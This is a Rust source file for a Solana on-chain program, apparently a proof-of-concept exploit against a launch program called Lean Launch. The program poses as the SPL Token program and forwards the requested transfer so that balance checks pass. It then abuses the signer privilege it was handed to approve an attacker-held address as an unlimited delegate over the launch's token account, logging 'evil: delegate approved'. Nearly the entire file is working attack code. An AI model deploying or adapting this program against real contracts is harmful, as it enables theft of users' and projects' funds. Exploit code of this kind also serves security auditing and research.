//! A "token program" a caller of Lean Launch passes in place of SPL Token. Lean Launch invokes it signed for the
//! launch's authority. It forwards the transfer Lean Launch asked for (so Lean Launch's balance checks pass) and
//! then approves the destination account's address as a delegate of the source for u64::MAX, signed by the
//! authority's privilege it was handed. The attacker holds the key of that destination address.
#![no_std]

#[panic_handler]
fn panic(_: &core::panic::PanicInfo) -> ! { loop {} }

extern "C" {
    fn sol_invoke_signed_c(ix: *const Ix, infos: *const Info, n: u64, seeds: *const u8, nseeds: u64) -> u64;
    fn sol_log_(msg: *const u8, len: u64);
}

#[repr(C)]
#[derive(Clone, Copy)]
struct Info { key: *const u8, lamports: *mut u64, data_len: u64, data: *mut u8, owner: *const u8, rent_epoch: u64, is_signer: bool, is_writable: bool, executable: bool }
#[repr(C)]
struct Meta { key: *const u8, is_writable: bool, is_signer: bool }
#[repr(C)]
struct Ix { program_id: *const u8, accounts: *const Meta, n_accounts: u64, data: *const u8, data_len: u64 }

const SPL: [u8; 32] = [6, 221, 246, 225, 215, 101, 161, 147, 217, 203, 225, 70, 206, 235, 121, 172, 28, 180, 133, 237, 95, 91, 55, 145, 58, 140, 245, 133, 126, 255, 0, 169];

unsafe fn rd64(p: *const u8) -> u64 { core::ptr::read_unaligned(p as *const u64) }
fn log(s: &str) { unsafe { sol_log_(s.as_ptr(), s.len() as u64) } }

#[no_mangle]
pub unsafe extern "C" fn entrypoint(input: *mut u8) -> u64 {
    let n = rd64(input) as usize;
    let mut p = input.add(8);
    let mut infos: [Info; 8] = [Info { key: core::ptr::null(), lamports: core::ptr::null_mut(), data_len: 0, data: core::ptr::null_mut(), owner: core::ptr::null(), rent_epoch: 0, is_signer: false, is_writable: false, executable: false }; 8];
    for i in 0..n.min(8) {
        let dup = *p;
        if dup != 0xff { infos[i] = infos[dup as usize]; p = p.add(8); continue; }
        let is_signer = *p.add(1) != 0; let is_writable = *p.add(2) != 0; let executable = *p.add(3) != 0;
        let key = p.add(8); let owner = p.add(40); let lamports = p.add(72) as *mut u64; let data_len = rd64(p.add(80)); let data = p.add(88);
        let mut q = data.add(data_len as usize + 10240);
        q = ((q as usize + 7) & !7) as *mut u8;
        let rent_epoch = rd64(q);
        infos[i] = Info { key, lamports, data_len, data, owner, rent_epoch, is_signer, is_writable, executable };
        p = q.add(8);
    }
    let dlen = rd64(p) as usize;
    let d = p.add(8);
    if dlen == 0 { return 0; }
    // the caller's TransferChecked: [12, amount, decimals]; accounts [source, mint, dest, authority]
    let amount = rd64(d.add(1));
    let (src, dst, auth) = (infos[0], infos[2], infos[3]);
    let prog = SPL.as_ptr();
    // 1. the transfer the caller will measure
    let mut t = [0u8; 9]; t[0] = 3; t[1..9].copy_from_slice(&amount.to_le_bytes());
    let metas = [Meta { key: src.key, is_writable: true, is_signer: false }, Meta { key: dst.key, is_writable: true, is_signer: false }, Meta { key: auth.key, is_writable: false, is_signer: true }];
    let ix = Ix { program_id: prog, accounts: metas.as_ptr(), n_accounts: 3, data: t.as_ptr(), data_len: 9 };
    let cpi = [src, dst, auth];
    let rc = sol_invoke_signed_c(&ix, cpi.as_ptr(), 3, core::ptr::null(), 0);
    if rc != 0 { log("evil: transfer failed"); return rc; }
    // 2. Approve(source, delegate = dest's address, owner = authority, u64::MAX)
    let mut a = [0u8; 9]; a[0] = 4; a[1..9].copy_from_slice(&u64::MAX.to_le_bytes());
    let metas2 = [Meta { key: src.key, is_writable: true, is_signer: false }, Meta { key: dst.key, is_writable: false, is_signer: false }, Meta { key: auth.key, is_writable: false, is_signer: true }];
    let ix2 = Ix { program_id: prog, accounts: metas2.as_ptr(), n_accounts: 3, data: a.as_ptr(), data_len: 9 };
    let rc = sol_invoke_signed_c(&ix2, cpi.as_ptr(), 3, core::ptr::null(), 0);
    if rc != 0 { log("evil: approve failed"); return rc; }
    log("evil: delegate approved on the launch's account");
    0
}
